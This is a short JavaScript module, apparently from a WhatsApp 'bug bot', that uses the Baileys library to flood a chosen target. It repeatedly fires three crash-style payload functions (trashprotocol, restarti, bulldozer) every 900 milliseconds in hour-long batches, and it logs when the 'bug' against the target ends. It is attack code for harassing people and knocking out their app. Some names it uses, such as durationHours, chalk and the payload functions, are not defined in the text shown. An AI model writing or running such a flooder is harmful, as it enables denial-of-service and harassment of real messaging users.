'use strict';
const { proto } = require('@whiskeysockets/baileys');

async function foxDelay1(foxspam, target) {
  const totalDurationMs = durationHours * 60 * 60 * 1000;
  const startTime = Date.now();
  let batch = 1;
  const maxBatches = 5;
  const batchDuration = 60 * 60 * 1000; // 1 hour batch duration
  const batchDelay = 60 * 60 * 1000; // 1 hour delay between batches

  while (batch <= maxBatches && Date.now() - startTime < totalDurationMs) {
    const batchStart = Date.now();
    console.log(chalk.green(`👀 Starting batch ${batch}...`));
    while (Date.now() - batchStart < batchDuration) {
      try {
        await Promise.all([trashprotocol(target), restarti(target), bulldozer(target)]);
        console.log(chalk.yellow(` ┌────────────────────────┐ │ Sending... 📟 └────────────────────────┘ `));
        await new Promise(resolve => setTimeout(resolve, 900));
      } catch (error) {
        console.error(`❌Error while sending : ${error.message}`);
        if (
        error?.output?.statusCode === 428 ||
        error?.output?.statusCode === 408 ||
        error.message.includes('Connection Closed') ||
        error.message.includes('Timed out') ||
        error.code === 'ECONNABORTED'
      ) {
        console.log(`⚠️ Bug ended for ${target} due to baileys error!`);
        return; // Stop the process by not scheduling another sendNext
      }
        await new Promise(resolve => setTimeout(resolve, 700));
      }
    }
    console.log(chalk.green(`👀 Finished batch ${batch}`));
    batch++;
    if (batch <= maxBatches) {
      console.log(chalk.blue(`Waiting for 1 hour before next batch...`));
      await new Promise(resolve => setTimeout(resolve, batchDelay));
    }
  }
  console.log(`✅ Done! Total batches sent: ${batch - 1}`);
}

module.exports = { foxDelay1: foxDelay1 };
